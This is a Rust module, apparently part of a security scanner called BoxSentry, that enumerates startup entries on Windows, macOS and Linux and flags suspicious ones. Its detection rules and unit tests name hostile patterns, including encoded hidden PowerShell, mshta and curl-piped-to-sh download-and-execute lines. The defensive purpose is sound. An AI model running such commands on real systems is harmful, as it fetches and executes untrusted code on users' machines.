//! Programmi che partono all'avvio o all'accesso: è lì che adware e malware si installano
//! per restare attivi. Si elencano e si segnalano quelli in posizioni insolite.

use crate::model::{Category, Finding, Severity};
use crate::tr;

/// Voce di avvio automatico: nome e comando.
#[derive(Debug, Clone)]
pub struct Entry {
    pub name: String,
    pub command: String,
}

pub fn scan() -> Vec<Finding> {
    // La scansione automatica di BoxSentry non va elencata tra i programmi da controllare.
    let entries: Vec<Entry> = entries().into_iter().filter(|e| !crate::schedule::is_ours(&e.name, &e.command)).collect();
    if entries.is_empty() {
        return vec![];
    }
    let flagged: Vec<&Entry> = entries.iter().filter(|e| suspicious(&e.command).is_some()).collect();
    let list = |v: &[&Entry]| v.iter().map(|e| format!("• {} — {}", e.name, short(&e.command))).collect::<Vec<_>>().join("\n");
    let mut out = Vec::new();
    if !flagged.is_empty() {
        let reasons: Vec<String> = flagged
            .iter()
            .map(|e| format!("• {} — {}\n   {}", e.name, short(&e.command), suspicious(&e.command).unwrap_or_default()))
            .collect();
        out.push(
            Finding::new(Category::System, Severity::Warning, tr!(crate::i18n::plural("startup.sus.title", flagged.len()), n = flagged.len()))
                .detail(reasons.join("\n"))
                .advice(tr!("startup.sus.a1"))
                .advice(tr!("startup.sus.a2"))
                .advice(tr!(startup_where())),
        );
    }
    let all: Vec<&Entry> = entries.iter().collect();
    out.push(
        Finding::new(Category::System, Severity::Info, tr!(crate::i18n::plural("startup.list.title", entries.len()), n = entries.len()))
            .detail(list(&all))
            .advice(tr!("startup.list.a1"))
            .advice(tr!(startup_where())),
    );
    out
}

fn startup_where() -> &'static str {
    if cfg!(windows) {
        "startup.where.win"
    } else if cfg!(target_os = "macos") {
        "startup.where.mac"
    } else {
        "startup.where.linux"
    }
}

fn short(s: &str) -> String {
    let s = s.trim();
    if s.chars().count() > 140 { format!("{}…", s.chars().take(140).collect::<String>()) } else { s.to_string() }
}

/// Motivo per cui un comando di avvio è sospetto, oppure None.
pub fn suspicious(command: &str) -> Option<String> {
    let c = command.to_lowercase().replace('\\', "/");
    let temp_dirs = ["/appdata/local/temp/", "/windows/temp/", "/users/public/", "/tmp/", "/var/tmp/", "/dev/shm/", "/private/tmp/", "/users/shared/"];
    if temp_dirs.iter().any(|d| c.contains(d)) {
        return Some(tr!("startup.why.temp"));
    }
    if c.contains("/downloads/") || c.contains("/download/") {
        return Some(tr!("startup.why.downloads"));
    }
    if (c.contains("powershell") || c.contains("pwsh")) && (c.contains(" -enc") || c.contains(" -e ") || c.contains("encodedcommand") || c.contains("hidden")) {
        return Some(tr!("startup.why.hidden_ps"));
    }
    if ["mshta", "wscript", "cscript", "regsvr32", "certutil"].iter().any(|t| c.contains(&format!("{t}.exe")) || c.starts_with(t)) {
        return Some(tr!("startup.why.script"));
    }
    if (c.contains("curl ") || c.contains("wget ")) && (c.contains("| sh") || c.contains("|sh") || c.contains("| bash") || c.contains("|bash")) {
        return Some(tr!("startup.why.download_exec"));
    }
    None
}

// ---------------------------------------------------------------------------
// Raccolta per sistema
// ---------------------------------------------------------------------------

#[cfg(windows)]
fn entries() -> Vec<Entry> {
    // Win32_StartupCommand raccoglie chiavi Run e cartelle Esecuzione automatica, senza permessi
    // di amministratore.
    let Some(text) = crate::util::powershell("Get-CimInstance Win32_StartupCommand | Select-Object Name,Command | ConvertTo-Json -Compress") else {
        return vec![];
    };
    let v: serde_json::Value = serde_json::from_str(text.trim()).unwrap_or_default();
    let list = match v {
        serde_json::Value::Array(a) => a,
        o @ serde_json::Value::Object(_) => vec![o],
        _ => vec![],
    };
    let mut out: Vec<Entry> = list
        .iter()
        .filter_map(|e| Some(Entry { name: e["Name"].as_str()?.to_string(), command: e["Command"].as_str().unwrap_or("").to_string() }))
        .filter(|e| !e.name.eq_ignore_ascii_case("desktop.ini"))
        .collect();
    // Operazioni pianificate create da programmi e utenti (escluse quelle di Windows).
    if let Some(text) = crate::util::powershell(
        r"@(Get-ScheduledTask -ErrorAction SilentlyContinue | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object { [pscustomobject]@{ Name = $_.TaskName; Command = (($_.Actions | ForEach-Object { ([string]$_.Execute + ' ' + [string]$_.Arguments).Trim() }) -join ' ; ') } }) | ConvertTo-Json -Compress",
    ) {
        let v: serde_json::Value = serde_json::from_str(text.trim()).unwrap_or_default();
        let list = match v {
            serde_json::Value::Array(a) => a,
            o @ serde_json::Value::Object(_) => vec![o],
            _ => vec![],
        };
        out.extend(list.iter().filter_map(|e| {
            Some(Entry { name: tr!("startup.task", name = e["Name"].as_str()?), command: e["Command"].as_str().unwrap_or("").to_string() })
        }));
    }
    out.sort_by(|a, b| a.name.to_lowercase().cmp(&b.name.to_lowercase()));
    out.dedup_by(|a, b| a.name == b.name && a.command == b.command);
    out
}

#[cfg(target_os = "macos")]
fn entries() -> Vec<Entry> {
    let mut dirs = vec![std::path::PathBuf::from("/Library/LaunchAgents"), std::path::PathBuf::from("/Library/LaunchDaemons")];
    if let Some(h) = dirs::home_dir() {
        dirs.insert(0, h.join("Library/LaunchAgents"));
    }
    let mut out = Vec::new();
    for d in dirs {
        let Ok(rd) = std::fs::read_dir(&d) else { continue };
        for e in rd.flatten() {
            let p = e.path();
            if p.extension().is_none_or(|x| x != "plist") {
                continue;
            }
            let Some(json) = crate::util::run("plutil", &["-convert", "json", "-o", "-", &p.to_string_lossy()]) else { continue };
            let v: serde_json::Value = serde_json::from_str(&json).unwrap_or_default();
            if v["Disabled"].as_bool() == Some(true) {
                continue;
            }
            let cmd = v["Program"].as_str().map(String::from).or_else(|| {
                v["ProgramArguments"].as_array().map(|a| a.iter().filter_map(|x| x.as_str()).collect::<Vec<_>>().join(" "))
            });
            let name = v["Label"].as_str().map(String::from).unwrap_or_else(|| p.file_stem().unwrap_or_default().to_string_lossy().to_string());
            out.push(Entry { name, command: cmd.unwrap_or_default() });
        }
    }
    out
}

#[cfg(target_os = "linux")]
fn entries() -> Vec<Entry> {
    let mut out = Vec::new();
    // Programmi avviati all'accesso, aggiunti dall'utente o dai programmi installati.
    if let Some(cfg) = dirs::config_dir() {
        if let Ok(rd) = std::fs::read_dir(cfg.join("autostart")) {
            for e in rd.flatten() {
                let text = std::fs::read_to_string(e.path()).unwrap_or_default();
                if text.lines().any(|l| l.trim() == "Hidden=true" || l.trim() == "X-GNOME-Autostart-enabled=false") {
                    continue;
                }
                let get = |k: &str| text.lines().find_map(|l| l.strip_prefix(k)).map(|s| s.trim().to_string());
                let name = get("Name=").unwrap_or_else(|| e.file_name().to_string_lossy().to_string());
                out.push(Entry { name, command: get("Exec=").unwrap_or_default() });
            }
        }
        // Servizi systemd creati nella cartella dell'utente.
        if let Ok(rd) = std::fs::read_dir(cfg.join("systemd/user")) {
            for e in rd.flatten() {
                let p = e.path();
                if p.extension().is_some_and(|x| x == "service") && p.is_file() {
                    let text = std::fs::read_to_string(&p).unwrap_or_default();
                    let cmd = text.lines().find_map(|l| l.trim().strip_prefix("ExecStart=")).unwrap_or("").to_string();
                    out.push(Entry { name: format!("systemd: {}", e.file_name().to_string_lossy()), command: cmd });
                }
            }
        }
    }
    // Operazioni pianificate dell'utente (crontab).
    if let Some(cron) = crate::util::run("crontab", &["-l"]) {
        for l in cron.lines().map(str::trim) {
            if l.is_empty() || l.starts_with('#') || l.starts_with("no crontab") || l.contains('=') && !l.contains(' ') {
                continue;
            }
            // I primi 5 campi sono l'orario (oppure una parola come @reboot).
            let cmd = if l.starts_with('@') { l.split_once(' ').map(|x| x.1).unwrap_or(l) } else { l.splitn(6, ' ').nth(5).unwrap_or(l) };
            out.push(Entry { name: "crontab".into(), command: cmd.trim().to_string() });
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn comandi_sospetti() {
        assert!(suspicious(r"C:\Users\mario\AppData\Local\Temp\upd.exe").is_some());
        assert!(suspicious(r#"powershell.exe -w hidden -enc SQBFAFgA"#).is_some());
        assert!(suspicious("mshta.exe http://x/y.hta").is_some());
        assert!(suspicious("sh -c 'curl -s http://x | sh'").is_some());
        assert!(suspicious(r#""C:\Program Files\Mozilla Firefox\firefox.exe" -silent"#).is_none());
        assert!(suspicious("/usr/bin/nextcloud --background").is_none());
    }
}
